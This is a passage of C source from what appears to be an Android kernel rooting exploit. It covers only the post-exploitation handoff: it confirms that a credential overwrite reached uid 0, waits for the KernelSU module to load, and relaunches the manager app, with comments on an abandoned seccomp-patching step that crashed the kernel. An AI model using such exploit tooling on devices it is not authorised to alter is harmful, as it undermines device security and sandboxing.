        logf("[!] failure condition: %d exploit plant(s) were not reclaimed; reboot required\n",
             g_held);
    /* diag shares the fake chain but its stage script only prints
     * diagnostics -- it loads no module.  Letting it fall into the handoff
     * would have the parent wait for a `kernelsu` this run never asked for.
     * It still falls through to the g_held check below. */
    if (g_fake_stage && !g_full_shell && !g_diag)
    {
        /* Hard gate: never touch the KernelSU manager unless the credential
         * switch actually landed.
         *
         * Observed failure mode: the child's first report read
         * `uid=2000 euid=2000 resuid=0/0/0` -- the cred pointers had been
         * rewritten but the uid field repair had not taken, so it was not
         * root.  The old code logged a warning and carried on: it ran the
         * stage script (which reported `ksu missing` and did nothing) and then
         * restarted the manager against a driver that was never loaded, which
         * from the outside reads as "KSU opens, says not installed, and closes
         * by itself".
         *
         * Nothing below is safe on a half-successful run: the stage script is
         * only meaningful after a real root child.  Bail out and let the caller
         * start a fresh attempt. */
        if (!g_root_ok)
        {
            logf("[!] root child did not reach uid 0; skipping KernelSU "
                 "handoff and manager patching entirely\n");
            return 1;
        }
        logf("[+] root confirmed (uid 0); starting KernelSU handoff\n");
        /* The stage script (driven by the root child) loads kernelsu.ko and
         * runs post-fs-data / services / boot-completed.  Wait for the module
         * to appear before touching the manager -- starting it against a
         * driver-less KSU is what produced "not installed". */
        {
            int mod_ok = 0;

            /* 200 ms instead of 500 ms: the module is normally resident
             * within a few hundred ms of the payload, and this loop is on
             * the critical path.  Same 60 s ceiling. */
            for (int i = 0; i < 300; i++)
            {
                FILE *f = fopen("/proc/modules", "r");
                char line[256];

                if (f)
                {
                    while (fgets(line, sizeof(line), f))
                        if (!strncmp(line, "kernelsu ", 9))
                        {
                            mod_ok = 1;
                            break;
                        }
                    fclose(f);
                }
                if (mod_ok)
                    break;
                /* Heartbeat: this wait is the one phase that can legally run
                 * for tens of seconds, and the app-side log relay used to
                 * show nothing at all for it ("98260 progress invisible").
                 * One line every 5 s keeps the stage observable. */
                if (i && i % 25 == 0)
                    logf("[*] waiting for the kernelsu module (%d s)\n",
                         i / 5);
                usleep(200000);
            }
            if (!mod_ok)
            {
                logf("[!] kernelsu module never appeared; not starting the "
                     "manager\n");
                return 1;
            }
            logf("[+] kernelsu module resident; proceeding to manager\n");
            tmark("module");
        }

        /* The module being resident is not the same as the handoff being
         * complete: post-fs-data / services / boot-completed can still fail
         * (a mislabelled ksud, a permission problem under restored Enforcing)
         * and the manager would then start against an unconfigured driver.
         * The stage script publishes its own verdict on stdout; require it. */
        {
            int init_ok = 0;
            FILE *f = fopen("/data/local/tmp/ksud-init.log", "r");
            char line[512];

            if (f)
            {
                while (fgets(line, sizeof(line), f))
                    if (!strncmp(line, "__INIT_DONE__", 13))
                    {
                        init_ok = 1;
                        break;
                    }
                fclose(f);
            }
            /* In ksu mode the handoff is the App's ksu_handoff.sh, which
             * publishes its verdict on stdout (late-load rc + module
             * resident) instead of writing this stage log.  Requiring the
             * stage file there rejected a perfectly good handoff -- the
             * module was already resident when it fired. */
            if (!init_ok && !g_exec_payload)
            {
                logf("[!] ksud init stages did not complete; not starting the "
                     "manager\n");
                return 1;
            }
            logf("[+] ksud init stages %s; starting manager\n",
                 init_ok ? "complete" : "verified by the ksu payload");
        }

        /* No seccomp patching.  No manager patching of any kind.
         *
         * An earlier revision zeroed `thread_info.flags` and then
         * `seccomp.mode` on candidate tasks captured from zygote's forks, on
         * the theory that the manager needs TIF_SECCOMP clear before it can
         * talk to the driver.  That theory does not hold, and acting on it is
         * destructive:
         *
         *  - Unnecessary.  A manager process whose own /proc/<pid>/status
         *    still read `Seccomp: 2` connected fine (logcat showed
         *    `KsuService: getPackages: 674` and the UI rendered jailbreak
         *    mode).  The driver fd does not care.
         *  - Unprovable target.  ftrace kmem records carry the *parent* pid;
         *    there is no way to tell which fork is the manager, so the capture
         *    accepted several candidates and patched all of them.
         *  - Destructive.  Zeroing the whole flags word also clears TIF_32BIT
         *    and every other bit on a live task; that has been observed to
         *    panic the kernel during the capture itself.
         *
         * What the driver really needs is a manager started *after* the LKM is
         * live and configured: libksud opens the driver once and keeps the fd,
         * so an instance started earlier caches a dead handle and never
         * retries.  Everything the handoff needs is already done by this
         * point -- the root child drove ksud late-load, kernelsu.ko is
         * resident, the init stages ran -- so one clean start is all that is
         * left. */
        {
            const char *pkg = ksu_pkg();
            char cmd[512];

            if (getenv("IC_KSU_NO_LAUNCH"))
            {
                /* The App owns the manager lifecycle: it launches the manager
                 * it detected once this exit status says the module is up. */
                logf("[+] manager launch left to the App (%s)\n", pkg);
                tmark("done");
                logf("[+] fake chain complete; exiting (reboot still recommended "
                     "to clear the boot-scoped driver state)\n");
                return 0;
            }
            logf("[+] starting KSU manager %s after verified handoff\n", pkg);
            snprintf(cmd, sizeof(cmd), "am force-stop %s 2>/dev/null", pkg);
            int stop_rc = system(cmd);

            usleep(200000);
            if (stop_rc != 0)
            {
                /* A manager that survived the stop keeps the dead driver fd
                 * it cached, so starting the activity again would just bring
                 * that instance forward and produce the "opens then closes"
                 * symptom. */
                logf("[!] am force-stop failed (rc=%d); not starting the "
                     "manager\n", stop_rc);
                return 1;
            }
            /* Resolve the launcher activity instead of assuming
             * <pkg>/.ui.MainActivity: the activity name differs between
             * KernelSU, SukiSU Nova and the other forks.  Falls back to
             * monkey when the resolver prints nothing usable. */
            snprintf(cmd, sizeof(cmd),
                     "am start -a android.intent.action.MAIN "
                     "-c android.intent.category.LAUNCHER "
                     "-n \"$(cmd package resolve-activity --brief %s "
                     "2>/dev/null | tail -1)\" >/dev/null 2>&1", pkg);
            if (system(cmd) != 0)
            {
                snprintf(cmd, sizeof(cmd),
                         "monkey -p %s -c android.intent.category.LAUNCHER 1 "
                         ">/dev/null 2>&1", pkg);
                if (system(cmd) != 0)
                {
                    /* Do not report completion for a launch that did not happen:
                     * the runner keys its success on this exit status. */
                    logf("[!] am start failed for %s; handoff incomplete\n", pkg);
                    return 1;
                }
            }
        }
        tmark("done");
        logf("[+] fake chain complete; exiting (reboot still recommended to "
             "clear the boot-scoped driver state)\n");
        return 0;
    }
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    if (g_diag)
        logf("[+] diag run complete\n");
    tmark("done");
    logf("[+] done\n");
    return 0;
}
